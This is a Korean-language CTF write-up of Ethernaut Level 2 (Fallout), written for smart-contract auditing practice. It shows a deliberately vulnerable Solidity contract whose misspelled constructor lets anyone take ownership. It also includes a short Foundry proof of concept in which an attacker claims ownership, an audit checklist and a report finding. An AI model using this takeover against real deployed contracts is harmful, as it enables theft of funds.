# Ethernaut Level 2: Fallout

> 한 줄 요약: **constructor라고 생각한 함수가 이름 오타로 평범한 public 함수가 됐다.**

## 목표
컨트랙트의 owner 되기

## 코드 (핵심)
```solidity
contract Fallout {
    address payable public owner;

    /* constructor */
    function Fal1out() public payable {
        owner = payable(msg.sender);
        allocations[owner] = msg.value;
    }

    function collectAllocations() public onlyOwner {
        payable(msg.sender).transfer(address(this).balance);
    }
}
```

## 생각 순서
1. 처음엔 `Fal1out`이 constructor로 작동하고 "돈 보낸 사람이 owner"라고 생각했다.
2. 글자를 한 자씩 비교: `Fallout`(소문자 l 두 개) vs `Fal1out`(숫자 **1**).
3. 옛날 Solidity(0.4.22 이전)는 **컨트랙트와 같은 이름의 함수**가 constructor. 오타가 나면 그냥 public 함수. 지금은 `constructor` 키워드만 인정.
4. 그래서 배포 직후 owner는 **0 주소**(아무도 안 넣음), 그리고 `Fal1out()`은 **아무나 언제든** 부를 수 있다.
5. `payable`은 "받을 수 있다"이지 "내야 한다"가 아니다. 0 ETH로 불러도 owner가 된다.
- `/* constructor */` 주석은 약속일 뿐. PasswordStore처럼 **주석과 코드의 차이**.

## PoC (Foundry)
```solidity
function setUp() public {
    vm.prank(deployer);
    level = new Fallout();
}

function testAttackerBecomesOwner() public {
    vm.prank(attacker);
    level.Fal1out();
    assertEq(level.owner(), attacker);
}
```
- 원본은 0.6 → 0.8로 옮김: pragma, SafeMath import·`using` 삭제, `.add(x)` → `+ x`, `msg.sender` → `payable(msg.sender)` (0.8에서 msg.sender는 그냥 `address`, `transfer`는 `address payable`만).

## 감사 체크
- constructor 역할 함수의 **이름이 정확한가**(구버전 코드), 아니면 `constructor` 키워드인가
- owner를 바꾸는 모든 경로에 접근 제어가 있나
- Foundry 린트 `missing-zero-check`: `sendAllocation`이 0 주소를 확인 안 함 → Low

## 리포트 한 줄
**[H-1] `Fallout::Fal1out` is a misspelled constructor left as a public function, so anyone can call it to become the owner and drain all funds via `collectAllocations`**
